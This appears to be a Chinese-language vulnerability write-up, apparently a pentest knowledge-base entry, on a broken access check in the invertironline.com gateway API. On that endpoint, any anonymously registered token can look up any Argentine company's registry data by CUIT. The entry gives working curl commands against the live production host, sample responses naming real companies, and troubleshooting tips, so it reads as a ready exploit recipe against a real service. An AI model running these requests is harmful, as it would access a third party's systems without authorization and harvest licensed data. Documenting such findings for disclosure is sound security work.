# /business-account/data?cuit= 任意企业 CUIT 查询（第三方企业登记数据 oracle）

## 结论
`GET https://gateway-api.invertironline.com/business-account/data?api-version=1&cuit={cuit}`
只校验 Bearer 令牌，**不校验该 CUIT 与令牌所属客户的关系**，直接透传下游
`onb-ms-onboarding-api /api/v1/PersonaJuridica/ObtenerDatoEmpresa`，返回 InfoExperto 商业登记库字段：

- `businessName`、成立日期、主营活动 id
- `phoneNumber`、`street`、`streetNumber`、省
- 增值税（IVA）状态

任意自注册账号即可把付费第三方数据源变成免费的任意查询 oracle。

## 前置条件
- gateway-api 公网可达；`curl --noproxy '*'`（代理页假 200 是本类第一误报源）。
- 任意邮箱匿名注册取得 `access_token`（见 kb `iol-gateway-business-account-register-unauth-oauth2-token-is`）。
- 目标 CUIT：11 位数字（阿根廷企业税号，`XX-XXXXXXXX-X` 去掉连字符），**含 mod-11 校验位**，乱填会 404/空。
- 请求间隔 ≥3s，只读。

## 复现步骤

### 1) 取令牌
（同上游条目：`POST /business-account/register?api-version=1`，body `{email,password,origen:1,version:1}`）

### 2) 查询企业 A
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" \
  'https://gateway-api.invertironline.com/business-account/data?api-version=1&cuit=30546689979'
```
实测 `200 / 415B`：
```json
{"cuit":"30546689979","businessName":"YPF SOCIEDAD ANONIMA","phoneNumber":54412000,
 "street":"GUEMES, MACACHA,BOULEVARD","streetNumber":"515", ...}
```

### 3) 门一：换第二个 CUIT，必须是另一家企业
```bash
curl ... '.../business-account/data?api-version=1&cuit=30703088534'
# 实测 200 / 403B：{"businessName":"MERCADOLIBRE S.R.L.","street":"CASEROS AV.","streetNumber":"3039", ...}
```
两键正文不同 ⇒ 逐键真实查询，不是静态回显。

### 4) 阴性对照
```bash
curl -sk --noproxy '*' -i '.../business-account/data?api-version=1&cuit=30546689979'
# 实测 401 / 142B
```
⇒ 端点确实要求令牌，但令牌可匿名无限获取，且无 CUIT 归属校验。

## 判据
1. 两个不同 CUIT 返回不同企业名/地址/电话（真实数据）；
2. 令牌所属账号自身无企业档案（`GET /business-account/status?api-version=1` → `{"name":"","cuit":null,"representatives":[]}`），
   与查询对象无归属关系；
3. 去掉 Authorization 401。

## 失败/误判排查
- `404`/空体：CUIT 校验位不对或该企业不在 InfoExperto 库；先用一个已知大企业 CUIT 做基线。
- `400`：漏 `api-version=1` 或缺 `cuit` 参数。
- `401`：token 过期（约 15 分钟）→ 重新注册。
- `500`：下游 onb-ms 故障；错误体可能带内部主机名（可作额外指纹，但不要据此宣称更多）。
- 假 200：代理页，`--noproxy '*'` 复核。

## 影响与边界（如实）
- 把按条计费的第三方企业登记数据开放成免费任意查询接口，可用于批量企业画像/情报收集。
- 返回的是**企业登记字段**（非个人 PII）；但违反第三方数据源许可，且下游接入身份未做归属绑定。
- 未验证是否存在按 CUIT 的写操作或更敏感分支。